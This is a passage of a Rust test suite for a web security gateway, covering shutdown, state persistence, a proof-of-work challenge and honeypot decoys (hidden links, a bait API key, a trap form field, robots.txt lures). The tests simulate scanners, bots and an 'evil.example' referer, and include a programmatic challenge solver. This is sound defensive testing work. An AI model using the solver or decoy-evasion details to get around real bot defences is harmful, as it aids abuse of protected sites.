    arrived.recv().await.unwrap();
    let started = std::time::Instant::now();
    stop.send(()).unwrap();

    // new connections are refused as soon as the shutdown starts
    wait_until_refused(addr).await;
    // the request in progress still gets its answer
    release.notify_one();
    let r = slow.await.unwrap();
    assert_eq!(r.status, StatusCode::OK);
    assert_eq!(r.body, "slow done");
    // and the gateway is done right after it, long before the 10 s grace period ends
    tokio::time::timeout(Duration::from_secs(5), server)
        .await
        .expect("shutdown within the grace period")
        .unwrap()
        .unwrap();
    assert!(started.elapsed() < Duration::from_secs(5));
    // with the decision log flushed
    let lines = std::fs::read_to_string(&log).unwrap();
    assert!(lines.lines().any(|l| l.contains("\"/slow\"")), "{lines}");
    drop(keep_alive);
    let _ = std::fs::remove_file(&log);
}

#[tokio::test]
async fn graceful_shutdown_closes_what_is_left_after_the_grace_period() {
    let (arrived_tx, mut arrived) = tokio::sync::mpsc::unbounded_channel();
    let up = start_slow_upstream(arrived_tx, Arc::new(tokio::sync::Notify::new())).await;
    let (addr, stop, server) = run_gateway(&format!(
        "upstream = \"http://{up}\"\nmode = \"detect\"\n[limits]\nshutdown_grace_secs = 1\n"
    ))
    .await;
    // a request whose upstream never answers
    let client = Client::builder(TokioExecutor::new()).build_http::<Full<Bytes>>();
    let stuck = tokio::spawn(async move {
        client
            .get(format!("http://{addr}/slow").parse().unwrap())
            .await
    });
    arrived.recv().await.unwrap();
    let started = std::time::Instant::now();
    stop.send(()).unwrap();
    tokio::time::timeout(Duration::from_secs(5), server)
        .await
        .expect("the gateway stops after the grace period")
        .unwrap()
        .unwrap();
    let took = started.elapsed();
    assert!(
        took >= Duration::from_secs(1) && took < Duration::from_secs(3),
        "{took:?}"
    );
    assert!(
        stuck.await.unwrap().is_err(),
        "the connection was closed at the deadline"
    );
    wait_until_refused(addr).await;
}

/// Solves the proof-of-work challenge in `page` the way the page's script does and
/// returns the clearance cookie (`pg_clearance=…`).
async fn solve_challenge(addr: SocketAddr, page: &str, xff: (&str, &str)) -> String {
    let vars = &page[page.find("var N=").unwrap()..];
    let nonce = between(vars, "var N=\"", "\"");
    let e = between(vars, ",E=", ",");
    let d: u32 = between(vars, ",D=", ",").parse().unwrap();
    let s = between(vars, ",S=\"", "\"");
    let counter = (0u64..)
        .find(|c| {
            let h = Sha256::digest(format!("{nonce}:{c}").as_bytes());
            pattern_guard_gateway::challenge::leading_zero_bits(&h) >= d
        })
        .unwrap();
    let verify = format!("/.pattern-guard/verify?n={nonce}&e={e}&d={d}&s={s}&c={counter}&j=1");
    let v = send(addr, "GET", &verify, &[xff], "").await;
    assert_eq!(v.status, StatusCode::NO_CONTENT);
    v.headers
        .get("set-cookie")
        .unwrap()
        .to_str()
        .unwrap()
        .split(';')
        .next()
        .unwrap()
        .to_string()
}

#[tokio::test]
async fn learned_state_survives_a_restart() {
    let up = start_upstream().await;
    let dir = std::env::temp_dir().join(format!("pg-e2e-persist-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();
    let path = dir.join("state.json");
    let toml = format!(
        "upstream = \"http://{up}\"\n[client_ip]\ntrusted_proxies = [\"127.0.0.1\"]\n[challenge]\ndifficulty = 8\n[access]\nchallenge = [\"192.0.2.60\"]\n[traps]\npaths = [\"/wp-login.php\"]\n[persistence]\npath = {:?}\ninterval_secs = 0\n",
        path.display().to_string()
    );
    let prober = ("x-forwarded-for", "203.0.113.51");
    let visitor = ("x-forwarded-for", "192.0.2.60");
    let html = ("accept", "text/html");
    let stopped = |server: tokio::task::JoinHandle<Result<(), String>>| async {
        tokio::time::timeout(Duration::from_secs(10), server)
            .await
            .expect("graceful shutdown")
            .unwrap()
            .unwrap()
    };

    // first run: a trap visit bans the prober, the visitor solves a challenge
    let (addr, stop, server) = run_gateway(&toml).await;
    let trap = send(addr, "GET", "/wp-login.php", &[prober], "").await;
    assert_eq!(trap.status, StatusCode::FORBIDDEN);
    assert_eq!(
        send(addr, "GET", "/shop", &[prober], "").await.status,
        StatusCode::FORBIDDEN
    );
    let page = send(addr, "GET", "/shop", &[visitor, html], "").await;
    assert_eq!(page.status, StatusCode::FORBIDDEN);
    let cookie = solve_challenge(addr, &page.body, visitor).await;
    let cleared = [visitor, ("cookie", cookie.as_str())];
    assert_eq!(
        send(addr, "GET", "/shop", &cleared, "").await.status,
        StatusCode::OK
    );
    stop.send(()).unwrap();
    stopped(server).await;

    // the shutdown saved both files: owner-only, no temporary file left
    let engine = dir.join("state.json.engine");
    for f in [&path, &engine] {
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            let mode = std::fs::metadata(f).unwrap().permissions().mode();
            assert_eq!(mode & 0o777, 0o600);
        }
        let mut tmp = f.as_os_str().to_owned();
        tmp.push(".tmp");
        assert!(!std::path::Path::new(&tmp).exists());
    }
    let read = |f: &std::path::Path| -> serde_json::Value {
        serde_json::from_slice(&std::fs::read(f).unwrap()).unwrap()
    };
    let saved = read(&path);
    assert!(saved["intel"].to_string().contains("203.0.113.51"));
    assert!(saved["challenge_secret"].is_string());
    let actors = read(&engine)["state"]["features"]["actors"]
        .as_array()
        .unwrap()
        .len();
    assert!(actors >= 2, "both clients were learned");

    // second run from the same file
    let (addr, stop, server) = run_gateway(&toml).await;
    assert_eq!(
        send(addr, "GET", "/shop", &[prober], "").await.status,
        StatusCode::FORBIDDEN,
        "the ban is still enforced"
    );
    assert_eq!(
        send(addr, "GET", "/shop", &cleared, "").await.status,
        StatusCode::OK,
        "the clearance cookie is still accepted"
    );
    assert_eq!(
        send(addr, "GET", "/shop", &[visitor, html], "")
            .await
            .status,
        StatusCode::FORBIDDEN,
        "and still needed"
    );
    stop.send(()).unwrap();
    stopped(server).await;
    let _ = std::fs::remove_dir_all(&dir);
}

// ---- [deception] ----

/// The home page of the small website `start_site` serves.
const SITE_HOME: &str = "<!doctype html><html><head><title>Shop</title></head><body>\
    <nav><a href=\"/products\">Products</a> <a href=\"/about\">About</a></nav>\
    <form method=\"post\" action=\"/contact\"><input name=\"email\" type=\"email\">\
    <textarea name=\"message\"></textarea><button>Send</button></form>\
    <form action=\"/search\"><input name=\"q\"></form></body></html>";

/// A body sent in these chunks, without a length (chunked).
struct Chunked(std::collections::VecDeque<Bytes>);

impl hyper::body::Body for Chunked {
    type Data = Bytes;
    type Error = Infallible;
    fn poll_frame(
        self: std::pin::Pin<&mut Self>,
        _: &mut std::task::Context<'_>,
    ) -> std::task::Poll<Option<Result<hyper::body::Frame<Bytes>, Infallible>>> {
        std::task::Poll::Ready(
            self.get_mut()
                .0
                .pop_front()
                .map(|b| Ok(hyper::body::Frame::data(b))),
        )
    }
}

type SiteBody = http_body_util::combinators::BoxBody<Bytes, Infallible>;

fn site_page(ctype: &str, body: impl Into<Bytes>) -> Response<SiteBody> {
    let mut r = Response::new(Full::new(body.into()).boxed());
    r.headers_mut()
        .insert("content-type", ctype.parse().unwrap());
    r
}

/// A small website: HTML pages with links and forms, robots.txt (404 with `x-robots:
/// none`; gzip-encoded when the request accepts gzip), a gzip page, a large page, a
/// streamed page (small and large) and a JSON API.
async fn start_site() -> SocketAddr {
    let l = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = l.local_addr().unwrap();
    tokio::spawn(async move {
        loop {
            let (s, _) = l.accept().await.unwrap();
            tokio::spawn(async move {
                let svc = service_fn(|req: Request<hyper::body::Incoming>| async move {
                    let html = "text/html; charset=utf-8";
                    let gzip = req
                        .headers()
                        .get("accept-encoding")
                        .is_some_and(|v| v.to_str().unwrap_or("").contains("gzip"));
                    let r = match req.uri().path() {
                        "/" => site_page(html, SITE_HOME),
                        "/products" => site_page(
                            html,
                            "<!doctype html><body><a href=\"/products/1\">Cup</a> <a href=\"/\">Home</a></body>",
                        ),
                        "/robots.txt" if req.headers().contains_key("x-robots") => {
                            let mut r = site_page(html, "<h1>Not found</h1>");
                            *r.status_mut() = StatusCode::NOT_FOUND;
                            r
                        }
                        "/robots.txt" if gzip => {
                            let mut r = site_page("text/plain", &b"\x1f\x8b\x08\x00compressed"[..]);
                            r.headers_mut()
                                .insert("content-encoding", "gzip".parse().unwrap());
                            r
                        }
                        "/robots.txt" => {
                            site_page("text/plain", "User-agent: *\nDisallow: /private/\n")
                        }
                        "/gz" => {
                            let mut r = site_page(html, &b"\x1f\x8b\x08\x00<body></body>"[..]);
                            r.headers_mut()
                                .insert("content-encoding", "gzip".parse().unwrap());
                            r
                        }
                        "/big" => site_page(
                            html,
                            format!("<!doctype html><body>{}</body>", "x".repeat(10_000)),
                        ),
                        p @ ("/stream" | "/stream-small") => {
                            let n = if p == "/stream" { 3000 } else { 200 };
                            let chunks = [
                                Bytes::from("<!doctype html><body>"),
                                Bytes::from("y".repeat(n)),
                                Bytes::from("y".repeat(n)),
                                Bytes::from("</body>"),
                            ];
                            let mut r = Response::new(Chunked(chunks.into()).boxed());
                            r.headers_mut()
                                .insert("content-type", html.parse().unwrap());
                            r
                        }
                        p if p.starts_with("/api/") => {
                            site_page("application/json", "{\"items\":[\"</body>\"]}")
                        }
                        p => site_page(
                            html,
                            format!("<!doctype html><body><p>{} {p}</p></body>", req.method()),
                        ),
                    };
                    Ok::<_, Infallible>(r)
                });
                let _ = http1::Builder::new()
                    .serve_connection(TokioIo::new(s), svc)
                    .await;
            });
        }
    });
    addr
}

/// The start tag around position `at` of `page` (`at` may be the space after `open`).
fn tag_around<'a>(page: &'a str, at: usize, open: &str) -> &'a str {
    let start = page[..=at].rfind(open).unwrap();
    &page[start..start + page[start..].find('>').unwrap()]
}

/// The decoys as an attacker reads them from a page: (hidden link, endpoint, key, field).
/// Their attributes come in an order of the deployment's.
fn read_decoys(page: &str) -> (String, String, String, String) {
    let link_tag = tag_around(page, page.find(" rel=\"nofollow\"").unwrap(), "<a ");
    let link = between(link_tag, "href=\"", "\"").to_string();
    let comment = between(page, "<!-- ", " -->");
    let endpoint = comment
        .split([' ', '=', '(', ')', ','])
        .find(|w| w.starts_with('/'))
        .unwrap()
        .to_string();
    let key = comment
        .split([' ', '=', '(', ')', ','])
        .rfind(|w| w.len() >= 30)
        .unwrap()
        .to_string();
    let field_tag = tag_around(page, page.find(" autocomplete=\"off\"").unwrap(), "<input ");
    let field = between(field_tag, "name=\"", "\"").to_string();
    (link, endpoint, key, field)
}

/// The links a browser shows (not the `hidden` ones), as paths.
fn visible_links(page: &str) -> Vec<String> {
    page.split("<a ")
        .skip(1)
        .map(|t| &t[..t.find('>').unwrap()])
        .filter(|t| !t.split_whitespace().any(|a| a == "hidden"))
        .map(|t| between(t, "href=\"", "\"").to_string())
        .collect()
}

async fn decoy_gateway(extra: &str) -> Gw {
    start_gateway_for(
        start_site().await,
        &format!(
            "{extra}\n[deception]\nenabled = true\nmax_body_bytes = 4096\n[[operations]]\nname = \"account\"\npath = \"/account\"\naccount = \"header:authorization\"\n"
        ),
    )
    .await
}

fn html_from(ip: &'static str) -> [(&'static str, &'static str); 2] {
    [("accept", "text/html"), ("x-forwarded-for", ip)]
}

#[tokio::test]
async fn decoys_are_injected_and_normal_browsing_never_touches_them() {
    let gw = decoy_gateway("").await;
    let home = send(gw.addr, "GET", "/", &html_from("203.0.113.70"), "").await;
    assert_eq!(home.status, StatusCode::OK);
    assert!(home.body.len() > SITE_HOME.len(), "{}", home.body);
    assert_eq!(
        home.headers["content-length"],
        home.body.len().to_string().as_str()
    );
    let (link, endpoint, key, field) = read_decoys(&home.body);
    let link_tag = tag_around(
        &home.body,
        home.body.find(" rel=\"nofollow\"").unwrap(),
        "<a ",
    );
    for attr in [" hidden", " aria-hidden=\"true\"", " tabindex=\"-1\""] {
        assert!(link_tag.contains(attr), "{link_tag}");
    }
    let field_tag = tag_around(
        &home.body,
        home.body.find(" autocomplete=\"off\"").unwrap(),
        "<input ",
    );
    for attr in [" hidden", " aria-hidden=\"true\"", " form=\""] {
        assert!(field_tag.contains(attr), "{field_tag}");
    }
    assert!(!home.body.contains("<script") && !home.body.contains("style="));
    // the field is in the POST form only
    let post_form = between(&home.body, "<form method=\"post\"", "</form>");
    assert!(post_form.contains(&field));
    assert!(!between(&home.body, "<form action=\"/search\"", "</form>").contains(&field));

    // a person browsing: the links they see, the forms as a browser submits them (the
    // honeypot field names another form, so it isn't sent), the search, robots.txt
    let me = html_from("203.0.113.70");
    let mut pages = vec![home.body.clone()];
    for path in visible_links(&home.body) {
        let r = send(gw.addr, "GET", &path, &me, "").await;
        assert_eq!(r.status, StatusCode::OK, "{path}");
        for next in visible_links(&r.body) {
            assert_eq!(
                send(gw.addr, "GET", &next, &me, "").await.status,
                StatusCode::OK
            );
        }
        pages.push(r.body);
    }
    let form = [
        ("accept", "text/html"),
        ("x-forwarded-for", "203.0.113.70"),
        ("content-type", "application/x-www-form-urlencoded"),
    ];
    let sent = send(
        gw.addr,
        "POST",
        "/contact",
        &form,
        "email=o%27brien%40example.com&message=Hello%21",
    )
    .await;
    assert_eq!(sent.status, StatusCode::OK);
    for path in [
        "/search?q=coffee+grinder",
        "/robots.txt",
        "/api/items",
        "/about",
    ] {
        assert_eq!(
            send(gw.addr, "GET", path, &me, "").await.status,
            StatusCode::OK,
            "{path}"
        );
    }
    let bans = send(gw.admin, "GET", "/bans", &[], "").await.body;
    assert!(!bans.contains("203.0.113.70"), "{bans}");
    let m = send(gw.admin, "GET", "/metrics", &[], "").await.body;
    assert!(!m.contains("pattern_guard_decoy_touches_total{"), "{m}");
    assert!(m.contains("pattern_guard_decoys_injected_total{response=\"html\"}"));
    // every page got the same decoys (one deployment)
    for p in &pages {
        assert!(p.contains(&link), "{p}");
    }
    assert!(!endpoint.is_empty() && !key.is_empty());
}

#[tokio::test]
async fn touching_a_decoy_bans_the_ip_and_account_and_challenges_the_subnet() {
    let gw = decoy_gateway("").await;
    let home = send(gw.addr, "GET", "/", &html_from("198.51.100.1"), "").await;
    let (link, endpoint, key, _) = read_decoys(&home.body);

    // an agent following the hidden link with its token
    let agent = [
        ("accept", "text/html"),
        ("x-forwarded-for", "203.0.113.80"),
        ("authorization", "Bearer agent-token"),
    ];
    let r = send(gw.addr, "GET", &link, &agent, "").await;
    assert_eq!(r.status, StatusCode::FORBIDDEN);
    assert!(r.body.contains("Access denied"), "{}", r.body);
    assert_eq!(
        send(gw.addr, "GET", "/products", &agent, "").await.status,
        StatusCode::FORBIDDEN
    );
    // the same token from another address is blocked too
    let moved = [
        ("x-forwarded-for", "198.51.100.80"),
        ("authorization", "Bearer agent-token"),
    ];
    let r = send(gw.addr, "GET", "/account", &moved, "").await;
    assert_eq!(r.status, StatusCode::FORBIDDEN);
    assert!(r.body.contains("\"blocked\""), "{}", r.body);
    // a neighbour in the /24 is challenged, not blocked; a stranger is let through
    let r = send(gw.addr, "GET", "/products", &html_from("203.0.113.81"), "").await;
    assert_eq!(r.status, StatusCode::FORBIDDEN);
    assert!(r.body.contains("var N=\""), "the proof-of-work page");
    let r = send(
        gw.addr,
        "GET",
        "/api/items",
        &[("x-forwarded-for", "203.0.113.82")],
        "",
    )
    .await;
    assert!(r.body.contains("challenge_required"), "{}", r.body);
    assert_eq!(
        send(gw.addr, "GET", "/products", &html_from("198.51.100.81"), "")
            .await
            .status,
        StatusCode::OK
    );
    // the key from the comment, the endpoint it names
    let r = send(
        gw.addr,
        "GET",
        "/api/items",
        &[("x-forwarded-for", "192.0.2.90"), ("x-api-key", &key)],
        "",
    )
    .await;
    assert_eq!(r.status, StatusCode::FORBIDDEN);
    let r = send(
        gw.addr,
        "GET",
        &endpoint,
        &[("x-forwarded-for", "192.0.2.91")],
        "",
    )
    .await;
    assert_eq!(r.status, StatusCode::FORBIDDEN);
    let bans = send(gw.admin, "GET", "/bans", &[], "").await.body;
    for (ip, why) in [
        ("203.0.113.80", "decoy link"),
        ("192.0.2.90", "decoy key"),
        ("192.0.2.91", "decoy endpoint"),
    ] {
        assert!(
            bans.contains(ip) && bans.contains(why),
            "{ip} {why}: {bans}"
        );
    }
    let m = send(gw.admin, "GET", "/metrics", &[], "").await.body;
    assert!(
        m.contains("pattern_guard_decoy_touches_total{decoy=\"link\",result=\"banned\"} 1"),
        "{m}"
    );
    assert!(
        m.contains("pattern_guard_blocked_total{layer=\"trap\"} 3"),
        "{m}"
    );
    // an unban (a mistake) lifts the account and subnet marks that client left
    let r = send(gw.admin, "POST", "/bans/unban?ip=203.0.113.80", &[], "").await;
    assert_eq!(r.status, StatusCode::OK);
    assert_eq!(
        send(gw.addr, "GET", "/account", &moved, "").await.status,
        StatusCode::OK
    );
    assert_eq!(
        send(gw.addr, "GET", "/products", &html_from("203.0.113.81"), "")
            .await
            .status,
        StatusCode::OK
    );
}

#[tokio::test]
async fn a_filled_honeypot_field_bans_even_in_detect_mode_but_is_enforced_only_in_prevent() {
    let gw = decoy_gateway("").await;
    let home = send(gw.addr, "GET", "/", &html_from("198.51.100.1"), "").await;
    let (_, _, _, field) = read_decoys(&home.body);
    let form = |ip: &'static str| {
        [
            ("x-forwarded-for", ip),
            ("content-type", "application/x-www-form-urlencoded"),
        ]
    };
    // sent empty (an old browser that ignores the `form` attribute): not a touch
    let r = send(
        gw.addr,
        "POST",
        "/contact",
        &form("203.0.113.90"),
        &format!("email=a%40b.example&{field}="),
    )
    .await;
    assert_eq!(r.status, StatusCode::OK);
    // filled in by a form-filling bot
    let r = send(
        gw.addr,
        "POST",
        "/contact",
        &form("198.51.100.95"),
        &format!("email=a%40b.example&{field}=https%3A%2F%2Fspam.example"),
    )
    .await;
    assert_eq!(r.status, StatusCode::FORBIDDEN);
    assert_eq!(
        send(
            gw.addr,
            "GET",
            "/",
            &[("x-forwarded-for", "198.51.100.95")],
            ""
        )
        .await
        .status,
        StatusCode::FORBIDDEN
    );

    let detect = decoy_gateway("mode = \"detect\"").await;
    let home = send(detect.addr, "GET", "/", &html_from("198.51.100.1"), "").await;
    assert!(
        home.body.contains(" rel=\"nofollow\""),
        "injected in detect mode too"
    );
    let (_, _, _, field) = read_decoys(&home.body);
    let r = send(
        detect.addr,
        "POST",
        "/contact",
        &form("198.51.100.96"),
        &format!("{field}=spam"),
    )
    .await;
    assert_eq!(r.status, StatusCode::OK, "detect mode never interferes");
    let bans = send(detect.admin, "GET", "/bans", &[], "").await.body;
    assert!(
        bans.contains("198.51.100.96") && bans.contains("decoy field"),
        "{bans}"
    );
}

#[tokio::test]
async fn robots_txt_lists_the_decoys_or_is_served() {
    let gw = decoy_gateway("").await;
    let home = send(gw.addr, "GET", "/", &html_from("198.51.100.1"), "").await;
    let (link, endpoint, _, _) = read_decoys(&home.body);
    // asked for gzip: the gateway fetches it uncompressed so the lines can be added
    let r = send(
        gw.addr,
        "GET",
        "/robots.txt",
        &[("accept-encoding", "gzip")],
        "",
    )
    .await;
    assert_eq!(r.status, StatusCode::OK);
    assert!(r.headers.get("content-encoding").is_none());
    assert!(r.body.starts_with("User-agent: *\n"), "{}", r.body);
    assert!(r.body.contains("Disallow: /private/\n"));
    assert!(r.body.contains(&format!("Disallow: {link}\n")));
    assert!(r.body.contains(&format!("Disallow: {endpoint}\n")));
    assert_eq!(
        r.headers["content-length"],
        r.body.len().to_string().as_str()
    );
    let only_robots: Vec<&str> = r
        .body
        .lines()
        .filter_map(|l| l.strip_prefix("Disallow: "))
        .filter(|p| *p != "/private/" && *p != link && *p != endpoint)
        .collect();
    assert_eq!(only_robots.len(), 2, "{}", r.body);
    // the application has none: a minimal one
    let r = send(gw.addr, "GET", "/robots.txt", &[("x-robots", "none")], "").await;
    assert_eq!(r.status, StatusCode::OK);
    assert!(
        r.headers["content-type"]
            .to_str()
            .unwrap()
            .starts_with("text/plain")
    );
    assert!(
        r.body.starts_with("User-agent: *\nDisallow: "),
        "{}",
        r.body
    );
    assert!(!r.body.contains("Not found"));
    // a crawler that ignores robots.txt
    let r = send(
        gw.addr,
        "GET",
        only_robots[0],
        &[("x-forwarded-for", "198.51.100.97")],
        "",
    )
    .await;
    assert_eq!(r.status, StatusCode::FORBIDDEN);
    let bans = send(gw.admin, "GET", "/bans", &[], "").await.body;
    assert!(
        bans.contains("198.51.100.97") && bans.contains("decoy robots"),
        "{bans}"
    );
}

#[tokio::test]
async fn a_decoy_a_browser_fetches_for_a_page_is_logged_and_bans_no_one() {
    let dir = std::env::temp_dir().join(format!("pg_gw_decoy_page_{}", std::process::id()));
    std::fs::create_dir_all(&dir).unwrap();
    let log = dir.join("decisions.jsonl");
    let _ = std::fs::remove_file(&log);
    let gw = decoy_gateway(&format!("[log]\ndecisions = \"{}\"", log.display())).await;
    let home = send(gw.addr, "GET", "/", &html_from("198.51.100.1"), "").await;
    let (link, _, key, _) = read_decoys(&home.body);

    // `![](<hidden link>)` posted in a comment: every viewer's browser fetches the image,
    // with the viewer's cookies
    let image = [
        ("x-forwarded-for", "203.0.113.60"),
        ("cookie", "session=viewer"),
        (
            "accept",
            "image/avif,image/webp,image/apng,image/*,*/*;q=0.8",
        ),
        ("sec-fetch-site", "same-origin"),
        ("sec-fetch-mode", "no-cors"),
        ("sec-fetch-dest", "image"),
    ];
    let r = send(gw.addr, "GET", &link, &image, "").await;
    assert_eq!(r.status, StatusCode::OK, "forwarded: {}", r.body);
    // a link to `/?q=<key>` on another site, clicked; the hidden link sent in an email
    // and opened from the mail application; an old browser loading the image
    let clicked = [
        ("x-forwarded-for", "203.0.113.61"),
        ("accept", "text/html"),
        ("sec-fetch-site", "cross-site"),
        ("sec-fetch-mode", "navigate"),
        ("sec-fetch-user", "?1"),
    ];
    let from_mail = [
        ("x-forwarded-for", "203.0.113.62"),
        ("accept", "text/html"),
        ("sec-fetch-site", "none"),
        ("sec-fetch-mode", "navigate"),
        ("sec-fetch-dest", "document"),
        ("sec-fetch-user", "?1"),
    ];
    let old_browser = [
        ("x-forwarded-for", "203.0.113.63"),
        (
            "accept",
            "image/webp,image/png,image/svg+xml,image/*;q=0.8,*/*;q=0.5",
        ),
    ];
    for (path, h) in [
        (format!("/?q={key}"), &clicked[..]),
        (link.clone(), &from_mail[..]),
        (link.clone(), &old_browser[..]),
    ] {
        let r = send(gw.addr, "GET", &path, h, "").await;
        assert_eq!(r.status, StatusCode::OK, "{path} {h:?}");
    }
    // the link posted in Slack (its previewer fetches it), a link to it on another site
    // opened in an old Safari (a Referer from that site), an old iPhone following a
    // redirect to it (no Fetch Metadata, no Referer)
    let host = gw.addr.to_string();
    let previewed = [
        ("x-forwarded-for", "203.0.113.65"),
        (
            "user-agent",
            "Slackbot-LinkExpanding 1.0 (+https://api.slack.com/robots)",
        ),
    ];
    let referred_by = [
        ("x-forwarded-for", "203.0.113.66"),
        ("accept", "text/html"),
        ("referer", "https://forum.example/thread/7"),
    ];
    let old_iphone = [
        ("x-forwarded-for", "203.0.113.67"),
        ("accept", "text/html"),
        (
            "user-agent",
            "Mozilla/5.0 (iPhone; CPU iPhone OS 15_7 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/15.6.6 Mobile/15E148 Safari/604.1",
        ),
    ];
    for h in [&previewed[..], &referred_by[..], &old_iphone[..]] {
        let r = send(gw.addr, "GET", &link, h, "").await;
        // forwarded, or challenged by the behavioural engine (a new client on an odd
        // path), never blocked
        let challenged = r.body.contains("challenge_required") || r.body.contains("var N=\"");
        assert!(
            r.status == StatusCode::OK || challenged,
            "{h:?}: {}",
            r.body
        );
    }
    // the key in the Referer (`<meta name=referrer content=unsafe-url>` on the attacker's
    // page) and in a cookie an attribution script filled from the landing URL: nothing
    let referred = [
        ("x-forwarded-for", "203.0.113.64"),
        ("referer", &format!("https://evil.example/{key}?k={key}")),
        ("cookie", &format!("utm_term={key}; session=viewer")),
    ];
    let r = send(gw.addr, "GET", "/products", &referred, "").await;
    assert_eq!(r.status, StatusCode::OK);
    // all of them keep browsing: no ban, no account or subnet mark
    for ip in [
        "203.0.113.60",
        "203.0.113.61",
        "203.0.113.62",
        "203.0.113.63",
    ] {
        let h = [("x-forwarded-for", ip), ("cookie", "session=viewer")];
        let r = send(gw.addr, "GET", "/products", &h, "").await;
        assert_eq!(r.status, StatusCode::OK, "{ip}");
    }
    let bans = send(gw.admin, "GET", "/bans", &[], "").await.body;
    assert!(!bans.contains("203.0.113.6"), "{bans}");
    // logged, so they stay visible
    let m = send(gw.admin, "GET", "/metrics", &[], "").await.body;
    for line in [
        "pattern_guard_decoy_touches_total{decoy=\"link\",result=\"logged\"} 6",
        "pattern_guard_decoy_touches_total{decoy=\"key\",result=\"logged\"} 1",
    ] {
        assert!(m.contains(line), "{line}: {m}");
    }
    assert!(!m.contains("result=\"banned\""), "{m}");
    let lines = log_lines(&log, 7).await;
    let logged: Vec<(String, String)> = (lines.iter())
        .flat_map(|v| {
            let action = v["pattern_guard"]["action"].as_str().unwrap().to_string();
            (v["pattern_guard"]["reasons"].as_array().unwrap().iter())
                .filter_map(|r| r.as_str())
                .filter(|r| r.starts_with("trap-log:decoy:"))
                .map(move |r| (action.clone(), r.to_string()))
                .collect::<Vec<_>>()
        })
        .collect();
    assert_eq!(logged.len(), 7, "{lines:?}");
    // not blocked (the behavioural engine may still delay a new client)
    assert!(logged.iter().all(|(a, _)| a != "block"), "{logged:?}");
    for want in [
        "trap-log:decoy:link (sec-fetch-site=same-origin)",
        "trap-log:decoy:key (sec-fetch-site=cross-site)",
        "trap-log:decoy:link (sec-fetch-user)",
        "trap-log:decoy:link (accept)",
        "trap-log:decoy:link (previewer)",
        "trap-log:decoy:link (referer)",
        "trap-log:decoy:link (old-safari)",
    ] {
        assert!(logged.iter().any(|(_, r)| r == want), "{want}: {logged:?}");
    }

    // the same link from curl or a script is a trap hit, also with a Referer from this
    // site (a crawling scanner's)
    let curl = [
        ("x-forwarded-for", "192.0.2.65"),
        ("accept", "*/*"),
        ("user-agent", "curl/8.5.0"),
    ];
    let referer = format!("http://{host}/");
    let crawler = [
        ("x-forwarded-for", "192.0.2.66"),
        ("referer", referer.as_str()),
    ];
    for h in [&curl[..], &crawler[..]] {
        let r = send(gw.addr, "GET", &link, h, "").await;
        assert_eq!(r.status, StatusCode::FORBIDDEN, "{h:?}");
    }
    let bans = send(gw.admin, "GET", "/bans", &[], "").await.body;
    assert!(
        bans.contains("192.0.2.65") && bans.contains("decoy link"),
        "{bans}"
    );
    assert!(bans.contains("192.0.2.66"), "{bans}");
    let _ = std::fs::remove_dir_all(&dir);
}

#[tokio::test]
async fn the_key_in_an_upload_or_on_an_exempted_route_bans_no_one() {
    // the WAF off, so it doesn't judge the HTML in these uploads; the decoys still look
    let gw = decoy_gateway(
        "[waf]\nenabled = false\nexclude_paths = [\"/hooks/\"]\n[[rules]]\nname = \"editor\"\npath = \"/cms/\"\naction = \"skip_waf\"",
    )
    .await;
    let home = send(gw.addr, "GET", "/", &html_from("198.51.100.1"), "").await;
    let page = home.body.clone();
    let (_, _, key, field) = read_decoys(&page);
    assert!(page.contains(&key) && page.contains(&field));
    let from = |ip: &'static str, ct: &'static str| [("x-forwarded-for", ip), ("content-type", ct)];
    let quoted = serde_json::to_string(&page).unwrap();

    // a HAR file of the page, sent to a support form
    let har = format!(
        "{{\"log\":{{\"version\":\"1.2\",\"entries\":[{{\"request\":{{\"method\":\"GET\",\"url\":\"https://shop.example/\"}},\"response\":{{\"status\":200,\"content\":{{\"mimeType\":\"text/html\",\"text\":{quoted}}}}}}}]}}}}"
    );
    let r = send(
        gw.addr,
        "POST",
        "/support/har",
        &from("203.0.113.71", "application/json"),
        &har,
    )
    .await;
    assert_eq!(r.status, StatusCode::OK, "{}", r.body);
    // the saved page uploaded as a file and pasted into the message
    let upload = format!(
        "--b\r\nContent-Disposition: form-data; name=\"file\"; filename=\"page.html\"\r\nContent-Type: text/html\r\n\r\n{page}\r\n--b\r\nContent-Disposition: form-data; name=\"message\"\r\n\r\n{page}\r\n--b--\r\n"
    );
    let mp = from("203.0.113.72", "multipart/form-data; boundary=b");
    let r = send(gw.addr, "POST", "/support/ticket", &mp, &upload).await;
    assert_eq!(r.status, StatusCode::OK);
    // an inline editor saving innerHTML, and a quote-reply of a post that shows the key
    let enc = |s: &str| -> String {
        s.bytes()
            .map(|b| match b {
                b'A'..=b'Z' | b'a'..=b'z' | b'0'..=b'9' => (b as char).to_string(),
                _ => format!("%{b:02X}"),
            })
            .collect()
    };
    let form = "application/x-www-form-urlencoded";
    let save = format!("title=Home&content={}", enc(&page));
    let r = send(
        gw.addr,
        "POST",
        "/pages/save",
        &from("203.0.113.73", form),
        &save,
    )
    .await;
    assert_eq!(r.status, StatusCode::OK);
    let reply = format!("message={}", enc(&format!("> the key was {key}\nThanks!")));
    let r = send(
        gw.addr,
        "POST",
        "/forum/reply",
        &from("203.0.113.74", form),
        &reply,
    )
    .await;
    assert_eq!(r.status, StatusCode::OK);
    // routes the operator exempted from payload inspection: a webhook, the editor (in
    // the body and the target)
    let hook = format!("token={key}&{field}=x");
    let r = send(
        gw.addr,
        "POST",
        "/hooks/billing",
        &from("203.0.113.75", form),
        &hook,
    )
    .await;
    assert_eq!(r.status, StatusCode::OK);
    let edit = format!("/cms/edit?q={key}");
    let h = [("x-forwarded-for", "203.0.113.76")];
    let r = send(gw.addr, "GET", &edit, &h, "").await;
    assert_eq!(r.status, StatusCode::OK);
    let bans = send(gw.admin, "GET", "/bans", &[], "").await.body;
    assert!(!bans.contains("203.0.113.7"), "{bans}");
    let m = send(gw.admin, "GET", "/metrics", &[], "").await.body;
    assert!(!m.contains("pattern_guard_decoy_touches_total{"), "{m}");

    // the key as a value of its own elsewhere: a client that read the comment; first in
    // a JSON body, too
    let r = send(
        gw.addr,
        "POST",
        "/login",
        &from("192.0.2.77", form),
        &format!("user=admin&password={key}"),
    )
    .await;
    assert_eq!(r.status, StatusCode::FORBIDDEN);
    let json = format!("{{\"api_key\":\"{key}\",\"limit\":10}}");
